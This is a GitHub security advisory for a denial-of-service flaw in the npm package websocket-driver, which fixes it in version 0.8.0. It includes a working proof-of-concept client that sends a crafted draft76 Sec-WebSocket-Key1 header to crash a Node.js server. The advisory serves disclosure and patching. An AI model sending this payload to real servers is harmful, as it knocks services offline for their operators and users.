---
id: "ghsa-c4gv-fww2-jp3r"
title: "GHSA-c4gv-fww2-jp3r: websocket-driver: Denial of service triggered by malformed Sec-WebSocket-Key1 header"
aliases:
  - "GHSA-c4gv-fww2-jp3r"
  - "CVE-2026-140003"
order: 79738798
ghsa:
  id: "GHSA-c4gv-fww2-jp3r"
  severity: "HIGH"
  published: "2026-12-01T18:23:50Z"
  modified: "2026-12-01T18:23:50Z"
  ecosystems:
    - "npm"
  packages:
    - "websocket-driver"
  cwes:
    - "CWE-248"
---

# GHSA-c4gv-fww2-jp3r: websocket-driver: Denial of service triggered by malformed Sec-WebSocket-Key1 header

| Field | Value |
| --- | --- |
| Advisory | GHSA-c4gv-fww2-jp3r |
| Aliases | CVE-2026-140003 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` |
| Weaknesses | [CWE-248](https://cwe.mitre.org/data/definitions/248.html) |
| Published | 2026-12-01T18:23:50Z |
| Modified | 2026-12-01T18:23:50Z |
| Reviewed by GitHub | 2026-12-01T18:23:50Z |
| Published by NVD | 2026-11-30T22:17:29Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | websocket-driver | introduced 0, fixed 0.8.0 |  |

## Details

##### Summary

An unauthenticated remote client can trigger an instant crash and denial of service by sending a WebSocket draft76 handshake with specially crafted headers.

##### Details

The `websocket-driver` library supports earlier versions of the WebSocket protocol from before the RFC was standardised, particularly the `draft75` and `draft76` versions. The `draft76` version's handshake involves the client sending two headers named `Sec-WebSocket-Key1` and `Sec-WebSocket-Key2`. A value is derived from each of these by extracting digits from them and dividing this value by the number of spaces in the header string. The derived values are each written into a buffer which is then hashed, and this process expects the values to fit inside 32 bits.

If the values are larger than 32 bits, this triggers an exception in Node's `Buffer` module and this causes the process to crash.

To mitigate this, the driver has been fixed to reject values that are too large, and support for draft protocol versions has been disabled by default. Servers wanting to continue to support these versions need to pass the option `allowDrafts: true` when creating a driver instance.

##### Proof of concept

Given a server using `websocket-driver` to handle WebSocket connections:

```js
const net = require('net')
const ws = require('websocket-driver')

let server = net.createServer((conn) => {
  let driver = ws.server()

  driver.on('connect', () => {
    if (ws.isWebSocket(driver)) driver.start()
  })

  driver.on('close', () => conn.end())
  conn.pipe(driver.io).pipe(conn)
})

server.listen(8000)
```

A client can connect and send a set of headers that will pass as a draft76 handshake, with a specially constructed `Sec-WebSocket-Key1` header:

```js
const net = require('net')

let tcp = net.connect(8000, '127.0.0.1')

tcp.on('connect', () => {
  tcp.write([
    'GET / HTTP/1.1',
    'Host: 127.0.0.1:8000',
    'Connection: upgrade',
    'Upgrade: websocket',
    'Sec-WebSocket-Key1: 858 993 4592',
    'Sec-WebSocket-Key2: 1 1',
    '',
    '12345678'
  ].join('\r\n'))
})
```

This will cause the server to crash on Node.js v22 and below.

##### Impact

An unauthenticated remote attacker can crash any Node.js process that accepts WebSocket upgrades through by sending a single HTTP request with a draft76 `Sec-WebSocket-Key1` header whose derived value exceeds 32 bits in size.

## References

- WEB: <https://github.com/faye/websocket-driver-node/security/advisories/GHSA-c4gv-fww2-jp3r>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-140003>
- WEB: <https://github.com/faye/websocket-driver-node/commit/851117d21fa8eb98f22856b5600e0688c5337214>
- PACKAGE: <https://github.com/faye/websocket-driver-node>
